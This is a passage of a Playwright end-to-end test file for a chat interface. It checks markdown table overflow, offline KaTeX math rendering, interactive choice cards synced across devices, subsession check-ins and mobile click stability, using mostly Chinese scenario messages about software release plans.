    const narrowShell = shells.nth(1)

    // Before horizontal scrolling: wide table overflows, narrow table does not trigger overflow/sticky cues
    await expect(wideShell).toHaveAttribute('data-overflow-x', 'true')
    await expect(wideShell).toHaveAttribute('data-can-scroll-right', 'true')
    await expect(wideShell).not.toHaveAttribute('data-can-scroll-left', 'true')
    await expect(narrowShell).not.toHaveAttribute('data-overflow-x', 'true')
    await expect(narrowShell).not.toHaveAttribute('data-can-scroll-left', 'true')
    await expect(narrowShell).not.toHaveAttribute('data-can-scroll-right', 'true')

    // Pre-scroll Range.getClientRects() containment, adjacent non-overlap, wrapping, and short-header single-line check
    const headerMetrics = await wideWrap.evaluate((wrapEl) => {
      const tableEl = wrapEl.querySelector('table') as HTMLTableElement
      const headers = [...wrapEl.querySelectorAll('thead th')] as HTMLTableCellElement[]
      const countLineBands = (rects: DOMRect[]) => {
        const bands: number[] = []
        for (const rect of rects) {
          if (rect.width <= 0 || rect.height <= 0) continue
          const centerY = rect.top + rect.height / 2
          if (!bands.some((y) => Math.abs(y - centerY) <= 4)) bands.push(centerY)
        }
        return bands.length
      }
      const cells = headers.map((th) => {
        const cellRect = th.getBoundingClientRect()
        const walker = document.createTreeWalker(th, NodeFilter.SHOW_TEXT)
        const textRects: DOMRect[] = []
        let node: Node | null = walker.nextNode()
        while (node) {
          if ((node.textContent ?? '').trim().length > 0) {
            const range = document.createRange()
            range.selectNodeContents(node)
            for (const rect of [...range.getClientRects()]) {
              if (rect.width > 0 && rect.height > 0) textRects.push(rect)
            }
          }
          node = walker.nextNode()
        }
        const style = getComputedStyle(th)
        return {
          text: (th.textContent ?? '').trim(),
          left: cellRect.left,
          right: cellRect.right,
          scrollWidth: th.scrollWidth,
          clientWidth: th.clientWidth,
          whiteSpace: style.whiteSpace,
          overflowWrap: style.overflowWrap,
          lineCount: countLineBands(textRects),
          textOverflowLeft: textRects.some((r) => r.left < cellRect.left - 1),
          textOverflowRight: textRects.some((r) => r.right > cellRect.right + 1),
          hasTextRects: textRects.length > 0,
        }
      })
      let adjacentOverlap = false
      for (let i = 0; i < cells.length - 1; i += 1) {
        if (cells[i]!.right > cells[i + 1]!.left + 1) adjacentOverlap = true
      }
      return {
        tableWordBreak: getComputedStyle(tableEl).wordBreak,
        adjacentOverlap,
        cells,
      }
    })

    expect(headerMetrics.tableWordBreak).toBe('normal')
    expect(headerMetrics.adjacentOverlap).toBe(false)
    expect(headerMetrics.cells).toHaveLength(6)
    for (const cell of headerMetrics.cells) {
      expect(cell.hasTextRects).toBe(true)
      expect(cell.whiteSpace).toBe('normal')
      expect(cell.overflowWrap).toBe('anywhere')
      expect(cell.scrollWidth).toBeLessThanOrEqual(cell.clientWidth + 1)
      expect(cell.textOverflowLeft).toBe(false)
      expect(cell.textOverflowRight).toBe(false)
    }
    // Long th:first-child (>11rem) and long unbroken th:nth-child(2) (>22rem) wrap cleanly onto multiple lines
    expect(headerMetrics.cells[0]!.lineCount).toBeGreaterThanOrEqual(2)
    expect(headerMetrics.cells[1]!.lineCount).toBeGreaterThanOrEqual(2)
    // Short headers remain single-line when space permits
    expect(headerMetrics.cells[2]!.lineCount).toBe(1)
    expect(headerMetrics.cells[3]!.lineCount).toBe(1)

    // Height & data-overflow-x remain stable across consecutive animation frames (zero resize oscillation)
    const frameSamples = await headerBubble.evaluate(async (bubbleEl) => {
      const targetShells = [...bubbleEl.querySelectorAll('.dot-markdown-table-shell')] as HTMLElement[]
      const samples: Array<Array<{ height: number; overflowX: string | null }>> = []
      for (let i = 0; i < 6; i += 1) {
        await new Promise<void>((resolve) => requestAnimationFrame(() => resolve()))
        samples.push(targetShells.map((el) => ({
          height: Math.round(el.getBoundingClientRect().height * 2) / 2,
          overflowX: el.getAttribute('data-overflow-x'),
        })))
      }
      return samples
    })
    const baselineSample = frameSamples[0]!
    for (const sample of frameSamples.slice(1)) {
      expect(sample).toEqual(baselineSample)
    }

    // Horizontal scrolling on wide table keeps sticky header & updates left scroll cue
    await wideWrap.evaluate((el) => { el.scrollLeft = el.scrollWidth })
    await expect(wideShell).toHaveAttribute('data-can-scroll-left', 'true')
    await expect(wideShell).not.toHaveAttribute('data-can-scroll-right', 'true')
    expect(await wideWrap.locator('thead th').first().evaluate((el) => getComputedStyle(el).position)).toBe('sticky')

    await flushPaint(page)
    await expect.poll(() => page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true)
  })

  test('Test 3c — Markdown KaTeX renders inline & display math offline while preserving currency and code', async ({ page, gateway }) => {
    const externalRequests: string[] = []
    page.on('request', (request) => {
      const url = request.url()
      if (/^https?:\/\//u.test(url) && !url.startsWith('http://127.0.0.1:') && !url.startsWith('http://localhost:')) {
        externalRequests.push(url)
      }
    })

    const mathMarkdown = [
      'TD 误差为 $\\delta_t$，当前估值 $V_\\phi(s_t)$，策略梯度 $\\nabla_\\theta \\log \\pi_\\theta(a_t|s_t) \\cdot \\delta_t$。',
      '',
      '$$\\delta_t = r_t + \\gamma V_\\phi(s_{t+1}) - V_\\phi(s_t)$$',
      '',
      '多行公式：',
      '',
      '$$',
      'J(\\theta) = \\mathbb{E}_{\\tau \\sim \\pi_\\theta} \\left[ \\sum_{t=0}^{T} \\gamma^t r_t \\right]',
      '$$',
      '',
      '预算范围从 $100 到 $200 之间，行内代码 `$\\delta_t$` 保持原样。',
    ].join('\n')

    await gateway.writeScenario({
      steps: [],
      variants: [{
        channel: 'worker',
        contains: '解释 Actor-Critic 公式',
        steps: [
          { type: 'update', update: { sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: mathMarkdown } } },
        ],
      }],
    })

    await openDot(page, gateway)
    const primary = page.getByRole('main')
    await sendMessage(primary, '解释 Actor-Critic 公式')

    const assistantBubble = primary.locator('article[data-variant="assistant"]').last()
    await expect(assistantBubble.locator('.katex-display')).toHaveCount(2, { timeout: 15_000 })
    expect(await assistantBubble.locator('.katex').count()).toBeGreaterThanOrEqual(5)
    await expect(assistantBubble.locator('code')).toHaveText('$\\delta_t$')
    await expect(assistantBubble).toContainText('预算范围从 $100 到 $200 之间')

    // Visible text (excluding hidden MathML annotations) must not leak raw LaTeX delimiters
    const visibleText = await assistantBubble.evaluate((el) => {
      const clone = el.cloneNode(true) as HTMLElement
      for (const m of clone.querySelectorAll('.katex-mathml, code')) m.remove()
      return clone.textContent ?? ''
    })
    expect(visibleText).not.toContain('\\delta_t')
    expect(visibleText).not.toContain('\\gamma')
    expect(visibleText).not.toContain('$$')

    // Inline KaTeX atoms like $\delta_t$ must never split across lines and must apply matching KaTeX .base/.sizing CSS
    const inlineDeltaMetrics = await assistantBubble.locator('p .katex').first().evaluate((katexEl) => {
      const katexStyle = getComputedStyle(katexEl)
      const baseEl = katexEl.querySelector('.base, .katex-base') as HTMLElement | null
      const baseStyle = baseEl ? getComputedStyle(baseEl) : null
      const glyphs = [...katexEl.querySelectorAll('.katex-html .mathnormal')] as HTMLElement[]
      const deltaEl = glyphs.find((el) => el.textContent === 'δ') ?? null
      const subEl = glyphs.find((el) => el.textContent === 't') ?? null
      const deltaRect = deltaEl?.getBoundingClientRect() ?? null
      const subRect = subEl?.getBoundingClientRect() ?? null
      return {
        overflowWrap: katexStyle.overflowWrap,
        wordBreak: katexStyle.wordBreak,
        baseDisplay: baseStyle?.display ?? null,
        baseWhiteSpace: baseStyle?.whiteSpace ?? null,
        sameLine: Boolean(deltaRect && subRect && subRect.left >= deltaRect.left && Math.abs(subRect.top - deltaRect.top) < Math.max(deltaRect.height, 14)),
        subscriptSmaller: Boolean(deltaEl && subEl && parseFloat(getComputedStyle(subEl).fontSize) < parseFloat(getComputedStyle(deltaEl).fontSize)),
      }
    })
    expect(inlineDeltaMetrics).toEqual({
      overflowWrap: 'normal',
      wordBreak: 'normal',
      baseDisplay: 'inline-block',
      baseWhiteSpace: 'nowrap',
      sameLine: true,
      subscriptSmaller: true,
    })

    // Zero external CDN requests (KaTeX CSS & fonts bundled locally) and zero horizontal page overflow
    expect(externalRequests).toEqual([])
    await flushPaint(page)
    await expect.poll(() => page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true)
  })
})

test.describe('Test 4 — Interactive Cards, Multi-Device Sync & Subsession Delivery', () => {
  test.use({ scenario: 'dynamic', routerEnabled: true, workerSlots: 2 })

  test('Single/Multi Choice, Cross-Device Live Sync, Subsession Direct Delivery & Stale Flip', async ({ page, browser, gateway }, info) => {
    test.slow()
    const chunk = (text: string) => ({
      type: 'update' as const,
      update: { sessionUpdate: 'agent_message_chunk', content: { type: 'text', text } },
    })

    await gateway.writeScenario({
      steps: [],
      variants: [
        {
          channel: 'router',
          startsWith: '请给出发布方案单选',
          steps: [
            {
              type: 'show_card',
              card: {
                title: '发布策略确认',
                body: '请选择本次上线方式：',
                fields: [{ label: '环境', value: 'production' }],
                choice: {
                  mode: 'single',
                  options: [
                    { id: 'blue', label: '蓝绿发布', description: '零停机切换流量', recommended: true },
                    { id: 'canary', label: '灰度发布', description: '先放量 10%' },
                  ],
                  allowOther: true,
                },
              },
              reply: '请直接点击下方发布方案：',
            },
          ],
        },
        {
          channel: 'router',
          contains: '发布策略确认',
          steps: [chunk('已确认采用蓝绿发布方案。')],
        },
        {
          channel: 'router',
          startsWith: '请给出检查项多选',
          steps: [
            {
              type: 'show_card',
              card: {
                title: '上线前检查项',
                choice: {
                  mode: 'multi',
                  options: [
                    { id: 'unit', label: '单元测试' },
                    { id: 'sec', label: '安全扫描' },
                    { id: 'perf', label: '性能压测' },
                  ],
                  submitLabel: '确认检查项',
                },
              },
              reply: '请勾选需要执行的检查项：',
            },
          ],
        },
        {
          channel: 'router',
          contains: '上线前检查项',
          steps: [chunk('已记录全部勾选的检查项。')],
        },
        {
          channel: 'worker',
          contains: '分析部署策略并请示',
          steps: [
            { type: 'gate', name: 'sub-checkin-1' },
            chunk('已完成部署分析，请拍板发布窗口？'),
          ],
        },
        {
          channel: 'router',
          contains: '请确认迁移方式',
          steps: [
            {
              type: 'show_card',
              card: {
                title: '迁移方案确认',
                choice: {
                  mode: 'single',
                  options: [
                    { id: 'online', label: '在线迁移', recommended: true },
                    { id: 'offline', label: '停机迁移' },
                  ],
                },
              },
              reply: '子会话等待你确认迁移方式：',
            },
          ],
        },
        {
          channel: 'router',
          contains: '请拍板发布窗口',
          steps: [
            {
              type: 'show_card',
              card: {
                title: '发布窗口确认',
                body: '子会话已完成风险评估，请选择发布时间：',
                choice: {
                  mode: 'single',
                  options: [
                    { id: 'now', label: '立即发布', recommended: true },
                    { id: 'tonight', label: '今晚发布' },
                  ],
                  allowOther: true,
                },
              },
              reply: '子会话等待你拍板发布窗口：',
            },
          ],
        },
        {
          channel: 'worker',
          contains: '立即发布',
          steps: [chunk('子会话已收到发布窗口：立即发布')],
        },
        {
          channel: 'worker',
          contains: '检查迁移脚本并请示',
          steps: [
            { type: 'gate', name: 'sub-checkin-2' },
            chunk('迁移脚本已核查，请确认迁移方式？'),
          ],
        },
        {
          channel: 'worker',
          contains: '我直接手动执行在线迁移',
          steps: [chunk('已收到手动迁移指令')],
        },
      ],
    })

    // Connect Device A (page) and Device B (separate browser context)
    await openDot(page, gateway)
    const deviceBInvite = await gateway.createPairing({ label: 'Device B', role: 'device', ttlSeconds: 600, maxUses: 1 })
    const contextB = await browser.newContext({
      baseURL: info.project.use.baseURL,
      viewport: info.project.use.viewport,
      isMobile: info.project.use.isMobile,
      hasTouch: info.project.use.hasTouch,
    })

    try {
      const pageB = await contextB.newPage()
      await pageB.goto('/')
      await acceptConsent(pageB)
      await pageB.getByRole('button', { name: '配对连接', exact: true }).click()
      await pairInSettings(pageB, deviceBInvite.pairing)
      await settingsDialog(pageB).getByRole('button', { name: '关闭', exact: true }).click()

      const primaryA = page.getByRole('main')
      const primaryB = pageB.getByRole('main')

      // 4a. Single-select card + cross-device instant sync via message.cards_updated
      await sendMessage(primaryA, '请给出发布方案单选')
      const singleCardA = primaryA.locator('section.choice-card[aria-label="发布策略确认"]')
      const singleCardB = primaryB.locator('section.choice-card[aria-label="发布策略确认"]')
      await expect(singleCardA).toBeVisible({ timeout: 15_000 })
      await expect(singleCardB).toBeVisible({ timeout: 15_000 })
      await expect(singleCardA).toHaveAttribute('data-status', 'open')
      await expect(singleCardB).toHaveAttribute('data-status', 'open')

      // Clicking "其他…" on same-session card immediately focuses composer textarea and attaches quote
      await singleCardA.getByRole('button', { name: '其他…', exact: true }).click()
      await expect(primaryA.locator('.composer-quote')).toBeVisible()
      await expect(draftBox(primaryA)).toBeFocused()
      await primaryA.getByRole('button', { name: '取消引用', exact: true }).click()
      await expect(primaryA.locator('.composer-quote')).toHaveCount(0)

      await singleCardA.getByRole('button', { name: /蓝绿发布/u }).click()
      await expect(singleCardA).toHaveAttribute('data-status', 'submitted', { timeout: 15_000 })
      await expect(singleCardB).toHaveAttribute('data-status', 'submitted', { timeout: 15_000 })
      await expect(singleCardB).toContainText('蓝绿发布')
      await expect(primaryA.getByText('已确认采用蓝绿发布方案。', { exact: true })).toBeVisible({ timeout: 15_000 })
      await expect(primaryB.getByText('已确认采用蓝绿发布方案。', { exact: true })).toBeVisible({ timeout: 15_000 })

      // 4b. Multi-select card submission
      await sendMessage(primaryA, '请给出检查项多选')
      const multiCardA = primaryA.locator('section.choice-card[aria-label="上线前检查项"]')
      const multiCardB = primaryB.locator('section.choice-card[aria-label="上线前检查项"]')
      await expect(multiCardA).toBeVisible({ timeout: 15_000 })
      await expect(multiCardB).toBeVisible({ timeout: 15_000 })

      const unitOpt = multiCardA.getByRole('checkbox', { name: /单元测试/u })
      const secOpt = multiCardA.getByRole('checkbox', { name: /安全扫描/u })
      await unitOpt.click()
      await secOpt.click()
      await expect(unitOpt).toHaveAttribute('aria-checked', 'true')
      await expect(secOpt).toHaveAttribute('aria-checked', 'true')
      await multiCardA.getByRole('button', { name: '确认检查项', exact: true }).click()

      await expect(multiCardA).toHaveAttribute('data-status', 'submitted', { timeout: 15_000 })
      await expect(multiCardB).toHaveAttribute('data-status', 'submitted', { timeout: 15_000 })
      await expect(primaryA.getByText('已记录全部勾选的检查项。', { exact: true })).toBeVisible({ timeout: 15_000 })

      // 4c. Subsession checkin card -> direct delivery to target subsession & checkin resolution
      const anchorMessage = primaryA
        .locator('li[data-message-id] article.thread-message[data-variant="assistant"]')
        .filter({ has: page.getByText('已记录全部勾选的检查项。', { exact: true }) })
      await expect(anchorMessage).toBeVisible({ timeout: 15_000 })
      const bubble = anchorMessage.locator('.thread-bubble[tabindex="0"]')
      await expect(bubble).toBeVisible({ timeout: 15_000 })
      await bubble.focus()
      await expect(bubble).toBeFocused()
      await expect(anchorMessage.locator('.message-actions')).toHaveCSS('pointer-events', 'auto')
      await anchorMessage.getByRole('button', { name: '转入子会话' }).click()
      const subPaneA = pane(page)
      await expect(subPaneA).toBeVisible()
      await subPaneA.getByRole('button', { name: '直接开始对话', exact: true }).click()
      await expect(subPaneA.getByRole('button', { name: '发送', exact: true })).toBeVisible({ timeout: 15_000 })

      await sendMessage(subPaneA, '分析部署策略并请示')
      await gateway.waitForGate('sub-checkin-1', 15_000)

      // Leave subsession so supervisor emits checkin to primary
      await subPaneA.getByRole('button', { name: '返回主对话', exact: true }).click()
      await expect(subPaneA).toHaveCount(0)
      await gateway.release('sub-checkin-1')

      const checkinCardA = primaryA.locator('section.choice-card[aria-label="发布窗口确认"]')
      const checkinCardB = primaryB.locator('section.choice-card[aria-label="发布窗口确认"]')
      await expect(checkinCardA).toBeVisible({ timeout: 20_000 })
      await expect(checkinCardB).toBeVisible({ timeout: 20_000 })
      // Redundant card source chip is suppressed when bubble already renders .thread-checkin-source
      const checkinBubbleA = checkinCardA.locator('xpath=ancestor::div[contains(@class,"thread-bubble")]')
      await expect(checkinBubbleA.locator('.thread-checkin-source')).toBeVisible()
      await expect(checkinCardA.locator('.choice-card-source')).toHaveCount(0)

      // Subsession card "其他…" focuses inline input and dismisses cleanly via Cancel and Escape
      await checkinCardA.getByRole('button', { name: '其他…', exact: true }).click()
      const inlineOtherInput = checkinCardA.locator('.choice-card-other-input')
      await expect(inlineOtherInput).toBeVisible()
      await expect(inlineOtherInput).toBeFocused()
      await checkinCardA.getByRole('button', { name: '取消', exact: true }).click()
      await expect(inlineOtherInput).toHaveCount(0)

      await checkinCardA.getByRole('button', { name: '其他…', exact: true }).click()
      await expect(inlineOtherInput).toBeVisible()
      await expect(inlineOtherInput).toBeFocused()
      await inlineOtherInput.fill('临时草稿')
      await inlineOtherInput.press('Escape')
      await expect(inlineOtherInput).toHaveCount(0)

      const [respondRes] = await Promise.all([
        page.waitForResponse((r) => new URL(r.url()).pathname === '/api/cards/respond' && r.request().method() === 'POST'),
        checkinCardA.getByRole('button', { name: /立即发布/u }).click(),
      ])
      expect(respondRes.status()).toBe(200)
      await expect(checkinCardA).toHaveAttribute('data-status', 'submitted', { timeout: 15_000 })
      await expect(checkinCardB).toHaveAttribute('data-status', 'submitted', { timeout: 15_000 })

      // Open subsession via bubble checkin source chip and confirm direct delivery + subsession worker reply
      await checkinBubbleA.locator('.thread-checkin-source').click()
      await expect(subPaneA).toBeVisible()
      await expect(subPaneA.getByText('子会话已收到发布窗口：立即发布', { exact: true })).toBeVisible({ timeout: 15_000 })

      // 4d. Direct manual reply in subsession flips open checkin card to stale
      await sendMessage(subPaneA, '检查迁移脚本并请示')
      await gateway.waitForGate('sub-checkin-2', 15_000)
      await subPaneA.getByRole('button', { name: '返回主对话', exact: true }).click()
      await expect(subPaneA).toHaveCount(0)
      await gateway.release('sub-checkin-2')

      const staleCardA = primaryA.locator('section.choice-card[aria-label="迁移方案确认"]')
      const staleCardB = primaryB.locator('section.choice-card[aria-label="迁移方案确认"]')
      await expect(staleCardA).toBeVisible({ timeout: 20_000 })
      await expect(staleCardB).toBeVisible({ timeout: 20_000 })
      await expect(staleCardA).toHaveAttribute('data-status', 'open')

      // Device B opens subsession (viewing alone keeps card open) then sends a direct manual reply
      const staleBubbleB = staleCardB.locator('xpath=ancestor::div[contains(@class,"thread-bubble")]')
      await expect(staleCardB.locator('.choice-card-source')).toHaveCount(0)
      await staleBubbleB.locator('.thread-checkin-source').click()
      const subPaneB = pane(pageB)
      await expect(subPaneB).toBeVisible()
      await flushPaint(page)
      await expect(staleCardA).toHaveAttribute('data-status', 'open')

      await sendMessage(subPaneB, '我直接手动执行在线迁移')
      await expect(subPaneB.getByText('已收到手动迁移指令', { exact: true })).toBeVisible({ timeout: 15_000 })

      // Device A's open checkin card immediately flips to stale via WS message.cards_updated
      await expect(staleCardA).toHaveAttribute('data-status', 'stale', { timeout: 15_000 })
      await expect(staleCardA).toContainText('子会话已有新进展')
      await expect(staleCardA.getByRole('button', { name: '进入子会话', exact: true })).toBeVisible()
    } finally {
      await contextB.close()
    }
  })
})

test.describe('Mobile ChoiceCard Click Stability (390×844)', () => {
  test.use({
    scenario: 'dynamic',
    routerEnabled: true,
    workerSlots: 2,
    viewport: { width: 390, height: 844 },
  })

  test('Clicking Other… on bottom-pinned ChoiceCards does not expand message actions or swallow first click', async ({ page, gateway }) => {
    const chunk = (text: string) => ({
      type: 'update' as const,
      update: { sessionUpdate: 'agent_message_chunk', content: { type: 'text', text } },
    })
    const longContext = Array.from(
      { length: 18 },
      (_, index) => `${index + 1}. 移动端滚动上下文检查项：确认消息列表超出视口高度并吸附在底部。`,
    ).join('\n')

    await gateway.writeScenario({
      steps: [],
      variants: [
        {
          channel: 'router',
          startsWith: '填充长对话用于移动端卡片点击测试',
          steps: [
            {
              type: 'show_card',
              card: {
                title: '主会话快速方案',
                body: '请选择一个方案或点击其他自定义回复：',
                choice: {
                  mode: 'single',
                  options: [
                    { id: 'fast', label: '立即执行', recommended: true },
                    { id: 'later', label: '稍后再议' },
                  ],
                  allowOther: true,
                },
              },
              reply: `${longContext}\n\n以上是完整上下文，请先确认主会话方案：`,
            },
          ],
        },
        {
          channel: 'worker',
          contains: '移动端请示子会话发布窗口',
          steps: [
            { type: 'gate', name: 'mobile-checkin-gate' },
            chunk('子会话已完成检查，请拍板移动端发布窗口？'),
          ],
        },
        {
          channel: 'router',
          contains: '请拍板移动端发布窗口',
          steps: [
            {
              type: 'show_card',
              card: {
                title: '移动端发布窗口确认',
                body: '子会话等待你选择或输入自定义发布时间：',
                choice: {
                  mode: 'single',
                  options: [
                    { id: 'now', label: '立刻发布', recommended: true },
                    { id: 'night', label: '夜间发布' },
                  ],
                  allowOther: true,
                },
              },
              reply: '子会话等待你拍板移动端发布窗口：',
            },
          ],
        },
      ],
    })

    await openDot(page, gateway)
    const primary = page.getByRole('main')
    await sendMessage(primary, '填充长对话用于移动端卡片点击测试')

    const primaryCard = primary.locator('section.choice-card[aria-label="主会话快速方案"]')
    await expect(primaryCard).toBeVisible({ timeout: 15_000 })

    // Ensure the thread scroller actually overflows and is pinned at bottom (the condition where +62px shift swallows clicks)
    const scroller = primary.locator('.dot-scroll')
    await expect.poll(async () => scroller.evaluate((el) => ({
      overflows: el.scrollHeight > el.clientHeight + 40,
      nearBottom: el.scrollHeight - el.clientHeight - el.scrollTop <= 24,
    }))).toEqual({ overflows: true, nearBottom: true })

    // 1. Bottom-most primary ChoiceCard: single plain .click() on Other… opens reply quote on first click without expanding .message-actions
    const primaryMessage = primaryCard.locator('xpath=ancestor::article[contains(@class,"thread-message")]')
    const primaryActions = primaryMessage.locator('.message-actions')
    await expect.poll(() => primaryActions.evaluate((el) => el.getBoundingClientRect().height)).toBe(0)

    await primaryCard.getByRole('button', { name: '其他…', exact: true }).click()
    await expect(primary.locator('.composer-quote')).toBeVisible()
    await expect(draftBox(primary)).toBeFocused()
    await expect.poll(() => primaryActions.evaluate((el) => el.getBoundingClientRect().height)).toBe(0)
    await primary.getByRole('button', { name: '取消引用', exact: true }).click()
    await expect(primary.locator('.composer-quote')).toHaveCount(0)

    // 2. Focusing .thread-bubble itself STILL expands .message-actions cleanly so bubble actions (e.g. Fork) remain usable
    const primaryBubble = primaryMessage.locator('.thread-bubble')
    await primaryBubble.focus()
    await expect.poll(() => primaryActions.evaluate((el) => el.getBoundingClientRect().height)).toBeGreaterThan(0)
    await primaryActions.getByRole('button', { name: '转入子会话' }).click()

    const subPane = pane(page)
    await expect(subPane).toBeVisible()
    await subPane.getByRole('button', { name: '直接开始对话', exact: true }).click()
    await expect(subPane.getByRole('button', { name: '发送', exact: true })).toBeVisible({ timeout: 15_000 })

    await sendMessage(subPane, '移动端请示子会话发布窗口')
    await gateway.waitForGate('mobile-checkin-gate', 15_000)
    await subPane.getByRole('button', { name: '返回主对话', exact: true }).click()
    await expect(subPane).toHaveCount(0)
    await gateway.release('mobile-checkin-gate')

    // 3. Bottom-most subsession checkin ChoiceCard: single plain .click() on Other… opens inline input on very first click
    const checkinCard = primary.locator('section.choice-card[aria-label="移动端发布窗口确认"]')
    await expect(checkinCard).toBeVisible({ timeout: 20_000 })
    await expect.poll(async () => scroller.evaluate((el) => ({
      overflows: el.scrollHeight > el.clientHeight + 40,
      nearBottom: el.scrollHeight - el.clientHeight - el.scrollTop <= 24,
    }))).toEqual({ overflows: true, nearBottom: true })

    const checkinMessage = checkinCard.locator('xpath=ancestor::article[contains(@class,"thread-message")]')
    const checkinActions = checkinMessage.locator('.message-actions')
    const otherButton = checkinCard.getByRole('button', { name: '其他…', exact: true })
    const inlineInput = checkinCard.locator('.choice-card-other-input')

    await expect(otherButton).toBeVisible()
    await expect.poll(() => checkinActions.evaluate((el) => el.getBoundingClientRect().height)).toBe(0)

    await otherButton.click()
    await expect(inlineInput).toBeVisible()
    await expect(inlineInput).toBeFocused()
    // Focus inside .choice-card must NOT expand .message-actions
    const actionsStateWhileFocused = await checkinActions.evaluate((el) => ({
      height: el.getBoundingClientRect().height,
      maxHeight: getComputedStyle(el).maxHeight,
    }))
    expect(actionsStateWhileFocused).toEqual({ height: 0, maxHeight: '0px' })

    // Escape closes inline input cleanly
    await inlineInput.fill('临时草稿')
    await inlineInput.press('Escape')
    await expect(inlineInput).toHaveCount(0)
    await expect(otherButton).toBeVisible()

    // 4. Realistic mousedown -> paint -> mouseup check: holding mouse down on Other… causes zero layout shift and opens on first release
    const beforeBox = await otherButton.boundingBox()
    expect(beforeBox).not.toBeNull()
    await page.mouse.move(beforeBox!.x + beforeBox!.width / 2, beforeBox!.y + beforeBox!.height / 2)
    await page.mouse.down()
    await flushPaint(page)
    const duringActionsHeight = await checkinActions.evaluate((el) => el.getBoundingClientRect().height)
    expect(duringActionsHeight).toBe(0)
    const duringBox = await otherButton.boundingBox()
    expect(duringBox).not.toBeNull()
    expect(Math.abs(duringBox!.y - beforeBox!.y)).toBeLessThan(4)
    await page.mouse.up()

    await expect(inlineInput).toBeVisible()
    await expect(inlineInput).toBeFocused()

    // Cancel button closes inline input cleanly without expanding .message-actions
    await checkinCard.getByRole('button', { name: '取消', exact: true }).click()
    await expect(inlineInput).toHaveCount(0)
    await expect(otherButton).toBeVisible()
    await expect.poll(() => checkinActions.evaluate((el) => el.getBoundingClientRect().height)).toBe(0)
  })
})

test.describe('Visual Showcase Screenshot Capture', () => {
  test.use({ scenario: 'dynamic' })

  test('Combined Inline Image + Generative UI Widget + Choice Card', async ({ page, gateway }, info) => {
    const screenshotDir = process.env.HACHIMI_RICH_REPLY_SCREENSHOT_DIR
    test.skip(!screenshotDir || info.project.use.browserName === 'webkit', 'Visual screenshot capture only on Chromium when HACHIMI_RICH_REPLY_SCREENSHOT_DIR is set')

    const chartBase64 = createChartPngBase64(240, 110)
    const calcHtml = buildInteractiveCalcHtml()

    await gateway.writeScenario({
      steps: [],
      variants: [{
        channel: 'worker',
        contains: '展示富媒体汇报',
        steps: [
          { type: 'update', update: { sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: '这是本季度预算汇报、交互计算器与确认选项：\n\n' } } },
          { type: 'report', name: 'chart.png', content: chartBase64, encoding: 'base64', embed: 'image', label: '季度趋势图' },
          { type: 'update', update: { sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: '\n\n' } } },
          { type: 'report', name: 'calc.html', content: calcHtml, embed: 'agent-embed', label: '月度预算计算器' },
          {
            type: 'show_card',
            card: {
              title: '下阶段方案确认',
              choice: {
                mode: 'single',
                options: [
                  { id: 'scale', label: '扩容集群', description: '提升峰值吞吐 2x', recommended: true },
                  { id: 'hold', label: '保持现状', description: '继续观察一周' },
                ],
                allowOther: true,
              },
            },
          },
        ],
      }],
    })

    await openDot(page, gateway)
    const primary = page.getByRole('main')
    await sendMessage(primary, '展示富媒体汇报')

    const bubble = primary.locator('article[data-variant="assistant"]').last()
    const img = bubble.locator('img.inline-image-img')
    await expect(img).toBeVisible({ timeout: 15_000 })
    await expect.poll(() => img.evaluate((el: HTMLImageElement) => el.complete && el.naturalWidth > 0)).toBe(true)

    const widget = bubble.locator('.widget-frame--inline')
    await expect(widget.frameLocator('iframe.widget-frame-iframe').locator('#total-value')).toHaveText('¥1200', { timeout: 15_000 })
    await expect(bubble.locator('section.choice-card[aria-label="下阶段方案确认"]')).toBeVisible({ timeout: 15_000 })

    await flushPaint(page)
    await expect.poll(() => page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true)

    const fileName = info.project.use.isMobile
      ? 'rich-reply-iphone-390x844.png'
      : 'rich-reply-mac-1280x800.png'
    await page.screenshot({ path: join(screenshotDir!, fileName), fullPage: false })

    // Also capture WidgetFullscreenModal showing live non-blank rendered widget
    if (!info.project.use.isMobile) {
      const expandBtn = widget.getByRole('button', { name: '全屏查看', exact: true })
      await expect(expandBtn).toBeVisible()
      await expandBtn.click()
      const modal = page.locator('dialog.widget-fullscreen-modal')
      await expect(modal).toBeVisible()
      const modalFrame = modal.frameLocator('iframe.widget-frame-iframe')
      await expect(modalFrame.locator('#total-value')).toHaveText('¥1200', { timeout: 15_000 })
      await modalFrame.locator('#add-btn').click()
      await expect(modalFrame.locator('#total-value')).toHaveText('¥1300')
      await flushPaint(page)
      await page.screenshot({ path: join(screenshotDir!, 'widget-fullscreen-modal.png'), fullPage: false })
      await modal.getByRole('button', { name: '关闭全屏视图', exact: true }).click()
      await expect(modal).toHaveCount(0)
    }
  })
})
